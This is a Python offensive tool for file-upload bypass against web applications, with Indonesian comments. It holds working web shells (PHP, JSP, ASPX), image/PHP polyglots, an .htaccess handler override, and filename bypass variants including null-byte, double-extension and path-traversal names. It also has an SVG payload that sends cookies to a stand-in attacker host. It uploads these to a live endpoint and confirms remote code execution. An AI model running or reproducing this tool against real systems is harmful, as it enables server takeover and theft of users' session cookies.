#!/usr/bin/env python3
"""offensive-file-upload - upload bypass operator.

Generates working polyglots (GIF/PHP, JPG/PHP, SVG-XSS, .htaccess), runs the bypass
matrix against a live endpoint (extension, content-type, magic bytes, filename
traversal, double extension), then verifies execution by fetching the shell.
"""
import argparse
import io
import os
import random
import string
import sys
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

SHELL_PHP = "<?php system($_GET['c']); ?>"
SHELL_JSP = '<%@ page import="java.util.*"%><% Process p=Runtime.getRuntime().exec(request.getParameter("c")); %>'
SHELL_ASPX = '<%@ Page Language="C#"%><% System.Diagnostics.Process.Start("cmd.exe","/c "+Request["c"]); %>'


def polyglot_gif_php():
    return b"GIF89a\x01\x00\x01\x00\x00\x00\x00;\n" + SHELL_PHP.encode()


def polyglot_jpg_php():
    # JPEG SOI + minimal frame, then PHP in a comment segment
    head = bytes.fromhex("ffd8ffe000104a46494600010100000100010000")
    return head + b"\xff\xfe\x00\x20" + SHELL_PHP.encode().ljust(32, b" ") + b"\xff\xd9"


def svg_xss(callback="https://ATTACKER/x.js"):
    return f"""<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('{callback}?'+document.domain)">
<script>fetch('{callback}?'+document.cookie)</script></svg>""".encode()


def htaccess():
    return b"AddType application/x-httpd-php .jpg .png .gif .txt\n"


def name_variants(base, ext_list):
    """Semua varian nama yang sering lolos filter naif."""
    rnd = "".join(random.choice(string.ascii_lowercase) for _ in range(6))
    out = []
    for ext in ext_list:
        out += [
            f"{base}_{rnd}.{ext}",
            f"{base}_{rnd}.{ext}.jpg",
            f"{base}_{rnd}.jpg.{ext}",
            f"{base}_{rnd}.{ext}%00.jpg",
            f"{base}_{rnd}.{ext};.jpg",
            f"{base}_{rnd}.{ext.upper()}",
            f"{base}_{rnd}.{ext}::$DATA",
            f"{base}_{rnd}.{ext}/",
        ]
    out += [
        f"../{base}_{rnd}.php",
        f"..%2f{base}_{rnd}.php",
        f"....//{base}_{rnd}.php",
        f"{base}_{rnd}.phtml",
        f"{base}_{rnd}.phar",
        f"{base}_{rnd}.php5",
        f"{base}_{rnd}.pht",
    ]
    return out


CT = ["image/gif", "image/jpeg", "image/png", "text/plain",
      "application/octet-stream", "application/x-php"]


def upload(url, field, filename, content, ctype, timeout, extra=None):
    boundary = "----mred" + "".join(random.choice(string.digits) for _ in range(12))
    parts = []
    if extra:
        for k, v in extra.items():
            parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="{k}"'
                         f'\r\n\r\n{v}\r\n'.encode())
    parts.append(
        (f'--{boundary}\r\nContent-Disposition: form-data; name="{field}"; '
         f'filename="{filename}"\r\nContent-Type: {ctype}\r\n\r\n').encode()
        + content + b"\r\n")
    body = b"".join(parts) + f"--{boundary}--\r\n".encode()
    return net.request(url, "POST", data=body, timeout=timeout,
                       headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})


def run(a):
    log.banner("file upload")
    if a.gen:
        os.makedirs(a.gen, exist_ok=True)
        files = {
            "shell.gif.php": polyglot_gif_php(),
            "shell.jpg.php": polyglot_jpg_php(),
            "shell.svg": svg_xss(a.callback),
            ".htaccess": htaccess(),
            "shell.phtml": SHELL_PHP.encode(),
            "shell.jsp": SHELL_JSP.encode(),
            "shell.aspx": SHELL_ASPX.encode(),
        }
        for name, blob in files.items():
            p = os.path.join(a.gen, name)
            open(p, "wb").write(blob)
            log.ok(f"{p}  {len(blob)}b")
        log.info("upload manual, lalu akses: shell.gif.php?c=id")
        return 0

    if not a.url:
        log.err("butuh --url endpoint upload (atau --gen DIR untuk bikin payload)")
        return 1

    ext_list = ["php", "phtml", "phar", "php5", "pht"]
    names = name_variants("mred", ext_list)
    payloads = [polyglot_gif_php(), polyglot_jpg_php(), SHELL_PHP.encode()]
    found = []

    log.info(f"uji {len(names)} nama x {len(CT)} content-type ke {a.url}")
    for i, filename in enumerate(names):
        content = payloads[i % len(payloads)]
        ctype = CT[i % len(CT)]
        r = upload(a.url, a.field, filename, content, ctype, a.timeout, a.extra_tuple())
        if r.error:
            continue
        body = r.text
        if r.status in (200, 201, 204) and not any(
                s in body.lower() for s in ("not allowed", "invalid", "error", "denied",
                                            "forbidden", "failed")):
            url = guess_url(a, filename)
            log.ok(f"{filename:<34} ct={ctype:<24} status={r.status} -> {url}")
            found.append((filename, ctype, r.status, url))
            if url and a.verify:
                check = net.get(url, timeout=a.timeout)
                if check.status == 200:
                    log.ok(f"    DAPAT DIAKSES: {url}")
                    if "<?php" in check.text or "mred" not in check.text:
                        ex = net.get(url + "?c=id", timeout=a.timeout)
                        if "uid=" in ex.text:
                            log.ok("    RCE TERKONFIRMASI: " + ex.text.strip()[:120])
    if not found:
        log.warn("nol bypass diterima; cek response body untuk alasan penolakan")
    if a.evidence and found:
        log.save(a.evidence, "upload.txt",
                 "\n".join("\t".join(map(str, f)) for f in found))
    return 0


def guess_url(a, filename):
    if a.base:
        return a.base.rstrip("/") + "/" + urllib.parse.quote(filename.split("/")[-1])
    return ""


def run_args_extra(a):
    out = {}
    for item in (a.form or []):
        if "=" in item:
            k, v = item.split("=", 1)
            out[k] = v
    return out


def add_args(p):
    p.add_argument("--url", default="", help="endpoint upload")
    p.add_argument("--gen", default="", help="folder untuk generate payload saja")
    p.add_argument("--field", default="file")
    p.add_argument("--base", default="", help="URL publik tempat file mendarat")
    p.add_argument("--form", nargs="*", default=None, help="field tambahan k=v")
    p.add_argument("--callback", default="https://ATTACKER/x.js")
    p.add_argument("--verify", action="store_true")
    p.add_argument("--timeout", type=float, default=20)
    p.add_argument("--evidence", default="")


# kecil, tapi dipakai di atas supaya argparse namespace tetap sederhana
class _Args:
    pass


def _extra_tuple(self):
    return run_args_extra(self)


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_file_upload", description=__doc__)
    add_args(ap)
    a = ap.parse_args()
    a.extra_tuple = lambda: run_args_extra(a)
    sys.exit(run(a))
